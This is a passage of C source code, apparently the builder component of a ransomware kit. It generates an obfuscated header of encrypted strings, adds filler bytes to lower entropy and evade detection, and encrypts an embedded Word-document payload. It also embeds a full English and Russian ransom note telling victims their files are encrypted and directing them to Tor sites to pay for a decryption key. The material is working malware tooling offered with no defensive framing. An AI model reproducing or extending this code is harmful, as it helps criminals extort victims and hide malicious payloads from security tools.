		"R_ENCRYPTED_STRING_DECRYPT_DONE_ALL_FILES_DECRYPTED",
		0x00
	);
	EncryptString(
		OutputConfigh,
		L"STATIC",
		sizeof(L"STATIC"),
		"R_ENCRYPTED_STRING_STATIC",
		0x00
	);

	EncryptString(
		OutputConfigh,
		L"BUTTON",
		sizeof(L"BUTTON"),
		"R_ENCRYPTED_STRING_BUTTON",
		0x00
	);
	EncryptString(
		OutputConfigh,
		"EDIT",
		sizeof("EDIT"),
		"R_ENCRYPTED_STRING_EDIT",
		0x00
	);

	EncryptString(
		OutputConfigh,
		L"EDIT",
		sizeof(L"EDIT"),
		"R_ENCRYPTED_STRING_EDIT_W",
		0x00
	);

	EncryptString(
		OutputConfigh,
		L"Your files have been encrypted",
		sizeof(L"Your files have been encrypted"),
		"R_ENCRYPTED_STRING_YOU_FILES_HAS_BEEN_ECRYPTED",
		0x00
	);
	//ransomware example
	//https://www.crowdstrike.com/cybersecurity-101/ransomware/ransomware-examples/
	//https://www.upguard.com/blog/ransomware-examples - Transaction id 

	wchar_t*DescriptionInMainWindow1 =
		L"Eng.\r\n"
		L"If you see this window, then YOU FILES HAVE BEEN ENCRYPTED with a strong algorithm.\r\n"
		L"Our encryption algorithms are very strong and your files are very well protected.\r\n"
		L"Only way to get your files back is pay decryption key.\r\n"
		L"Do not try to recover your files without decryption key, you may damage them and then they will be impossible to recover.\r\n"
		L"---\r\n"
		L"DO NOT RENAME OR MOVE THE ENCRYPTED FILES\r\n"
		L"NOT DELETE THIS PROGRAM, BECAUSE ITS NEDED TO DECRYPT YOUR FILES\r\n"
		L"---\r\n"
		L"Steps to get decryption key:\r\n"
		L"1. Download and install tor-browser: https://torproject.org/ \r\n"
		L"2. In tor browser open our website, where you can read how decrypt your files:\r\n";

	wchar_t*DescriptionInMainWindow2 =
		L"\r\n"
		L"Рус.\r\n"
		L"Если вы видите это окно, значит ВАШИ ФАЙЛЫ БЫЛИ ЗАШИФРОВАНЫ мощным алгоритмом шифрования.\r\n"
		L"Наши алгоритмы шифрования очень мощные, поэтому ваши файлы можем расшифровать только мы.\r\n"
		L"Единственный способ получить свои файлы назад - это заплатить нам и получить ключ расшифровки.\r\n"
		L"Не пытайтесь восстановить свои файлы без ключа расшифровки, по итогу файлы могут быть только повреждены.\r\n"
		L"---\r\n"
		L"НЕ ПЕРЕИМЕНОВЫВАЙТЕ И НЕ ПЕРЕМЕЩАЙТЕ ЗАШИФРОВАНЫЕ ФАЙЛЫ\r\n"
		L"НЕ УДАЛЯЙТЕ ДАННУЮ ПРОГРАММУ, ПОТОМУ ЧТО ОНА НУЖНА ДЛЯ ДЕШИФРОВКИ ФАЙЛОВ\r\n"
		L"---\r\n"
		L"Шаги для получения ключа дешифровки:\r\n"
		L"1. Cкачайте и установите tor браузер: https://torproject.org/ \r\n"
		L"2. В tor браузере откройте наш веб сайт, где вы можете прочесть как дешифровать файлы:\r\n"
		;
	wchar_t*DescriptionInMainWindow3 =
		L"\r\n"
		;
	size_t LengthTorLinksStrings = 0;

	for (int i = 0; i < CountTorLinks; i++) {
		LengthTorLinksStrings += (wcslen(L"	") * sizeof(wchar_t) * 2);
		LengthTorLinksStrings += ((wcslen(TorOnionLinks[i]) * sizeof(wchar_t) * 2) + 30);
		LengthTorLinksStrings += (wcslen(L"\r\n") * sizeof(wchar_t) * 2);
	}

	
	wchar_t* DescriptionInMainWindowWithTorLink = (wchar_t*)malloc(
		wcslen(DescriptionInMainWindow1) * sizeof(wchar_t) + 
		wcslen(DescriptionInMainWindow2) * sizeof(wchar_t) +
		wcslen(DescriptionInMainWindow3) * sizeof(wchar_t) +
		LengthTorLinksStrings
	);

	DescriptionInMainWindowWithTorLink[0] = L'\0';
	wcscat(DescriptionInMainWindowWithTorLink, DescriptionInMainWindow1);
	for (int i = 0; i < CountTorLinks; i++) {
		wcscat(DescriptionInMainWindowWithTorLink, L"	");
		wcscat(DescriptionInMainWindowWithTorLink, TorOnionLinks[i]);
		wcscat(DescriptionInMainWindowWithTorLink, L"\r\n");
	}
	wcscat(DescriptionInMainWindowWithTorLink, DescriptionInMainWindow2);
	for (int i = 0; i < CountTorLinks; i++) {
		wcscat(DescriptionInMainWindowWithTorLink, L"	");
		wcscat(DescriptionInMainWindowWithTorLink, TorOnionLinks[i]);
		wcscat(DescriptionInMainWindowWithTorLink, L"\r\n");
	}
	wcscat(DescriptionInMainWindowWithTorLink, DescriptionInMainWindow3);

	EncryptString(
		OutputConfigh,
		DescriptionInMainWindowWithTorLink,
		wcslen(DescriptionInMainWindowWithTorLink) * sizeof(wchar_t) + sizeof(wchar_t),
		"R_ENCRYPTED_STRING_DESCRIPTION_IN_MAIN_WINDOW",
		0x00
	);

	EncryptString(
		OutputConfigh,
		L"Decrypt",
		sizeof(L"Decrypt"),
		"R_ENCRYPTED_STRING_DECRYPT",
		0x00
	);


	EncryptString(
		OutputConfigh,
		L"Query code. Enter this code in internet page",
		sizeof(L"Query code. Enter this code in internet page"),
		"R_ENCRYPTED_STRING_ENTER_THIS_CODE_IN_INTERNET_PAGE",
		0x00
	);

	EncryptString(
		OutputConfigh,
		L"Enter decryption key from internet page below",
		sizeof(L"Enter decryption key from internet page below"),
		"R_ENCRYPTED_STRING_ENTER_KEY_FROM_INTERNET_PAGE_BELOW",
		0x00
	);

	EncryptString(
		OutputConfigh,
		"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_",
		sizeof("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_"),
		"R_ENCRYPTED_STRING_BASE_64_ENCODE_SEQUENCE",
		0x00
	);

	static const unsigned char _DecodeSeqURL[] = {
	77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77,
	77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77,
	77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 62, 77, 77,
	52, 53, 54, 55, 56, 57, 58, 59, 60, 61, 77, 77, 77, 77, 77, 77,
	77,  0,  1,  2,  3,  4,  5,  6,  7,  8,  9, 10, 11, 12, 13, 14,
	15, 16, 17, 18, 19, 20, 21, 22, 23, 24, 25, 77, 77, 77, 77, 63,
	77, 26, 27, 28, 29, 30, 31, 32, 33, 34, 35, 36, 37, 38, 39, 40,
	41, 42, 43, 44, 45, 46, 47, 48, 49, 50, 51
	};

	EncryptString(
		OutputConfigh,
		_DecodeSeqURL,
		sizeof(_DecodeSeqURL),
		"R_ENCRYPTED_STRING_BASE_64_DECODE_SEQUENCE",
		0x00
	);

	if(IsEncryptedStringsInTable)
		fprintf(OutputConfigh, "};\n");

	if (IsIncludeDocPaylod) {
		uint32_t WordDocumentLength2 = _RCodeEncrypt(WordDocument, WordDocument, WordDocumentLength, DocPayloadEncryptionKey);

		fprintf(OutputConfigh, "static const unsigned char EncryptedPayloadDocument[] = { \n");
		for (int i = 0, count = 0; i < WordDocumentLength2; i++) {
			if (count == 14) {
				fprintf(OutputConfigh, "0x%02x%c\n", (((uint8_t*)WordDocument)[i]), (i == (WordDocumentLength2 - 1)) ? ' ' : ',');
				count = 0;
			}
			else {
				fprintf(OutputConfigh, "0x%02x%c", (((uint8_t*)WordDocument)[i]), (i == (WordDocumentLength2 - 1)) ? ' ' : ',');
				count++;
			}
		}
		fprintf(OutputConfigh, "};\n");
	}

	/////////////////////////////
	fflush(OutputConfigh);
	fclose(OutputConfigh);
	return 0;
}



static void EncryptString(
	FILE* DestFile,
	char* Src, 
	size_t Len,
	char* VarName, 
	uint8_t EntropySameByte
) {
	if (!IsEncryptedStringsInTable) {
		EncryptString2(DestFile, Src, Len, VarName, EntropySameByte);
		return;
	}

	static int CurEncriptedString = 0;
	char* Buf = alloca(Len * 2 + 4);

	uint32_t Key = Rrand() * Rrand() + Rrand();

	uint32_t EncryptedSize = _RCodeEncrypt(Src, Buf, Len, Key);

	if (CurEncriptedString == 0) {
		//typedef struct ENCRYPTED_STRING {
		//	unsigned int key;
		//	unsigned short size;
		//	char *encodedString;
		//}ENCRYPTED_STRING;

		fprintf(DestFile,
			"\n#pragma pack(push)\n"
			"#pragma pack(1)\n"
			"\ntypedef struct ENCRYPTED_STRING {\n"
			"\tunsigned int Key;\n"
			"\tunsigned short Size;\n"
			"\tchar *EncodedString;\n"
			"}ENCRYPTED_STRING;\n"
			"#pragma pack(pop)\n\n"
			"static const ENCRYPTED_STRING __EncryptedStrings[] = {\n"
		);

	}

	fprintf(DestFile, "#define %s %i\n", VarName, CurEncriptedString);
	fprintf(DestFile, "{%u,%u,\"", Key, (unsigned int)((unsigned short)EncryptedSize ^ (unsigned short)Key));

	for (size_t i = 0; i < EncryptedSize; i++) {
		fprintf(DestFile, "\\x%02x", ((uint8_t*)Buf)[i]);
		fflush(DestFile);
	}

	size_t AddBytesToDecreeseEntropy2 = (AntientropyValue <= 0)? 0 : (Rrand() % AntientropyValue);

	for (size_t i = 0; i < AddBytesToDecreeseEntropy2; i++) {
		fprintf(DestFile, "\\x%02x", EntropySameByte);
		fflush(DestFile);
	}

	fprintf(DestFile, "\"},\n");
	CurEncriptedString++;
}


static void EncryptString2(
	FILE* DestFile,
	char* Src,
	size_t Len,
	char* VarName,
	uint8_t EntropySameByte
) {
	char* Buf = alloca(Len * 2 + 4);

	uint32_t Key = Rrand() * Rrand() + Rrand();

	uint32_t EncryptedSize = _RCodeEncrypt(Src, Buf, Len, Key);

	fprintf(DestFile, "#define %s {", VarName);

	for (size_t i = 0; i < EncryptedSize; i++) {
		fprintf(DestFile, "0x%02x%c", ((uint8_t*)Buf)[i], (i == (EncryptedSize - 1)) ? ' ' : ',');
		fflush(DestFile);
	}

	size_t AddBytesToDecreeseEntropy2 = (AntientropyValue <= 0) ? 0 : (Rrand() % AntientropyValue);

	for (size_t i = 0; i < AddBytesToDecreeseEntropy2; i++) {
		fprintf(DestFile, ",0x%02x", EntropySameByte);
		fflush(DestFile);
	}

	fprintf(DestFile, "};const int __l=%u;const unsigned int __k=%u;\n", (unsigned int)(EncryptedSize ^ (uint32_t)((unsigned short)Key)), (unsigned int)Key);
}

static uint32_t R_FORCEINLINE _RCodeEncrypt(const void* Source, void* Dest, uint32_t Size, uint32_t _Seed) {
	register const uint8_t* v = (uint8_t*)Source;
	register uint8_t* d = (uint8_t*)Dest;
	register uint32_t i = 0;
	register uint32_t di = 0;
	register uint32_t Seed = _Seed;

	for (; i < Size; i++, di++) {
		d[di] = v[i] ^ (((Seed = Seed * 214013UL + 2531011UL) >> 16) & 0xff);
		if (IsZeroAfterEachEncriptedByte) {
			di++;
			d[di] = 0;
		}
	}

	return di;
}

static uint32_t RCalcHashStringLowerCaseW(const wchar_t* ptr) {
	register uint32_t Hash = 0;
	wchar_t Buf[2];
	Buf[1] = L'\0';
	for (wchar_t* ch = ptr; *ch != L'\0'; ch++) {
		Buf[0] = *ch;
		CharLowerW(Buf);
		Hash = 31u * Hash + ((uint32_t)((uint8_t)((char*)Buf)[0]));
		Hash = 31u * Hash + ((uint32_t)((uint8_t)((char*)Buf)[1]));
	}
	return Hash;
}

static uint32_t Seed;

static void Rsrand(unsigned int _Seed) {
	Seed = (uint32_t)_Seed;
}

static int Rrand(void) {
	return ((Seed = Seed * 214013UL + 2531011UL) & 0x7ffffffful);
}


static const unsigned char _DecodeChain[] = {
	77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77,
	77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77,
	77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 62, 77, 77, 77, 63,
	52, 53, 54, 55, 56, 57, 58, 59, 60, 61, 77, 77, 77, 77, 77, 77,
	77,  0,  1,  2,  3,  4,  5,  6,  7,  8,  9, 10, 11, 12, 13, 14,
	15, 16, 17, 18, 19, 20, 21, 22, 23, 24, 25, 77, 77, 77, 77, 77,
	77, 26, 27, 28, 29, 30, 31, 32, 33, 34, 35, 36, 37, 38, 39, 40,
	41, 42, 43, 44, 45, 46, 47, 48, 49, 50, 51
};

static const unsigned char _DecodeSeqURL[] = {
	77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77,
	77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77,
	77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 77, 62, 77, 77,
	52, 53, 54, 55, 56, 57, 58, 59, 60, 61, 77, 77, 77, 77, 77, 77,
	77,  0,  1,  2,  3,  4,  5,  6,  7,  8,  9, 10, 11, 12, 13, 14,
	15, 16, 17, 18, 19, 20, 21, 22, 23, 24, 25, 77, 77, 77, 77, 63,
	77, 26, 27, 28, 29, 30, 31, 32, 33, 34, 35, 36, 37, 38, 39, 40,
	41, 42, 43, 44, 45, 46, 47, 48, 49, 50, 51
};

static const unsigned char CodeChainBase64[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
static const unsigned char CodeChainBase64URL[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";

int base64_encode(bool isUrl, bool AddEq, uint8_t* SrcData, size_t SrcDataSize, char* DestStr, size_t DestStrSize) {
	int Written = 0;
	const unsigned char* CodeChain = (isUrl) ? CodeChainBase64URL : CodeChainBase64;
	const unsigned char* s = (const unsigned char*)SrcData;
	size_t MaxDataSize = (DestStrSize / 4) * 3;
	const unsigned char* sm = s + min(SrcDataSize, MaxDataSize);
	unsigned char* d = (unsigned char*)DestStr;

	while ((sm - s) > 2) {
		*d++ = CodeChain[(s[0] >> 2) & 0x3f];
		*d++ = CodeChain[((s[0] & 3) << 4) | (s[1] >> 4)];
		*d++ = CodeChain[((s[1] & 0x0f) << 2) | (s[2] >> 6)];
		*d++ = CodeChain[s[2] & 0x3f];
		s += 3;
	}
	if ((sm - s) > 0) {
		*d++ = CodeChain[(s[0] >> 2) & 0x3f];
		if ((sm - s) == 1) {
			*d++ = CodeChain[(s[0] & 3) << 4];
			if (AddEq) *d++ = '=';
		}
		else {
			*d++ = CodeChain[((s[0] & 3) << 4) | (s[1] >> 4)];
			*d++ = CodeChain[(s[1] & 0x0f) << 2];
		}
		if (AddEq) *d++ = '=';
	}
	*d = '\0';
	return d - (unsigned char*)DestStr;
}


int base64_decode(bool IsUrl, bool IsReadEq, const char* src_string, size_t input_length, void* dst_buf, size_t size_dst_buf) {

	char* Seq = _DecodeChain;
	if (IsUrl)
		Seq = _DecodeSeqURL;

	if (input_length == 0)
		input_length = strlen(src_string);

	for (int i = 0, m = input_length; i < m; i++) {
		if (IsReadEq) {
			if ((i == (m - 1)) && (src_string[m - 1] == '='))
				continue;
			if ((i == (m - 2)) && (src_string[m - 2] == '='))
				continue;
		}
		if (src_string[i] >= sizeof(_DecodeChain))
			return -1;
		if (Seq[src_string[i]] == 77)
			return -1;
	}


	size_t a = input_length % 4;
	size_t output_len = input_length / 4 * 3;

	if (IsReadEq && (src_string[input_length - 1] == '=')) (output_len)--;
	if (IsReadEq && (src_string[input_length - 2] == '=')) (output_len)--;
	if (!IsReadEq && a > 0) output_len += (a - 1);

	if (output_len > size_dst_buf)
		output_len = size_dst_buf;



	unsigned char* d_buf = (char*)dst_buf;
	int j = 0;
	for (int i = 0; i < input_length;) {

		uint32_t sextet_a = ((IsReadEq) ? (src_string[i] == '=') : (i >= input_length)) ? 0 & i++ : Seq[src_string[i++]];
		uint32_t sextet_b = ((IsReadEq) ? (src_string[i] == '=') : (i >= input_length)) ? 0 & i++ : Seq[src_string[i++]];
		uint32_t sextet_c = ((IsReadEq) ? (src_string[i] == '=') : (i >= input_length)) ? 0 & i++ : Seq[src_string[i++]];
		uint32_t sextet_d = ((IsReadEq) ? (src_string[i] == '=') : (i >= input_length)) ? 0 & i++ : Seq[src_string[i++]];

		uint32_t triple = (sextet_a << 3 * 6)
			+ (sextet_b << 2 * 6)
			+ (sextet_c << 1 * 6)
			+ (sextet_d << 0 * 6);

		if (j < output_len) d_buf[j++] = (triple >> 2 * 8) & 0xFF;
		if (j < output_len) d_buf[j++] = (triple >> 1 * 8) & 0xFF;
		if (j < output_len) d_buf[j++] = (triple >> 0 * 8) & 0xFF;
	}
	return output_len;
}

///////////////////////////////////////////




